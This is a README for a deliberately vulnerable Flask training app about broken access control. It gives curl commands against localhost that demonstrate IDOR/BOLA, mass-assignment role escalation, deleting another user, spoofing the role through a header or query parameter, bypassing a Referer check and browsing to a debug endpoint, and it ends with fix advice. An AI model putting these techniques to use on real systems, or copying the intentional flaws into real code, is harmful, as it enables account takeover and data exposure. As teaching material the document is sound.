# Broken Access Control (BAC) Demo – Python/Flask


## Quick start
```bash
python3 -m venv .venv
source .venv/bin/activate  # Windows: .venv\Scripts\activate
pip install -r requirements.txt
python app.py
# App runs at http://127.0.0.1:5000
```

### Seed data
Users:
- `alice` (id=1, role=user)
- `bob` (id=2, role=user)
- `charlie` (id=3, role=admin)

Orders:
- id=1 owner_id=1
- id=2 owner_id=2
- id=3 owner_id=1

Login is **username-only** (no password), on purpose.

## Endpoints & Vulnerabilities

### 1) Public user listing (forced browsing / missing authz)
```bash
curl http://127.0.0.1:5000/api/users
```

### 2) Login (no password)
```bash
curl -X POST http://127.0.0.1:5000/login -H 'Content-Type: application/json' \
  -d '{"username":"alice"}'
```
### 3) IDOR/BOLA on user profile
Any logged-in user can fetch any user by ID:
```bash
# while logged in (use a cookie jar):
curl -c /tmp/c.jar -b /tmp/c.jar -X POST http://127.0.0.1:5000/login -H 'Content-Type: application/json' -d '{"username":"alice"}'
curl -b /tmp/c.jar http://127.0.0.1:5000/api/users/3   # view charlie (admin)
```

### 4) Mass assignment -> role escalation
```bash
# Alice promotes herself to admin
curl -b /tmp/c.jar -X PATCH http://127.0.0.1:5000/api/users/1 \
  -H 'Content-Type: application/json' \
  -d '{"role":"admin"}'

# Re-login so the session picks up the new role (this app *doesn't* refresh session role)
curl -b /tmp/c.jar -c /tmp/c.jar -X POST http://127.0.0.1:5000/login \
  -H 'Content-Type: application/json' -d '{"username":"alice"}'
```

### 5) BOLA on orders (horizontal privilege escalation)
```bash
# Alice can read Bob's order (owner_id=2)
curl -b /tmp/c.jar http://127.0.0.1:5000/orders/2
```

### 6) Destructive action missing authz
```bash
# Alice deletes Bob (id=2)
curl -b /tmp/c.jar -X POST http://127.0.0.1:5000/api/users/2/delete
```

### 7) Client-controlled "role" for admin panel
```bash
curl -b /tmp/c.jar 'http://127.0.0.1:5000/admin?role=admin'
# or with header
curl -b /tmp/c.jar -H 'X-Role: admin' http://127.0.0.1:5000/admin
```

### 8) Referer-based control
```bash
# Fails:
curl -b /tmp/c.jar http://127.0.0.1:5000/export

# Bypass by spoofing Referer:
curl -b /tmp/c.jar -H 'Referer: http://127.0.0.1:5000/dashboard' http://127.0.0.1:5000/export
```

### 9) Forced browsing to debug endpoint
```bash
curl http://127.0.0.1:5000/debug
```

## Fix suggestions (high level)
- Enforce server-side authorization checks based on session identity and role for **every** object access (users, orders, exports, etc.).
- Replace ID-based fetching with ownership checks (e.g., `owner_id == session.user_id`) or proper role checks.
- Use **allow-lists** for updates (avoid mass-assignment); never let clients set `role`, `balance`, or similar sensitive fields.
- Lock down admin routes to server-side session `role == admin` only; ignore client inputs like query params/headers.
- Do not rely on `Referer` for auth; implement real checks.
- Hide debug and backup endpoints behind proper auth or disable in prod.
- Use stronger auth (passwords or SSO) and secure session configuration.
# Simple_BAC
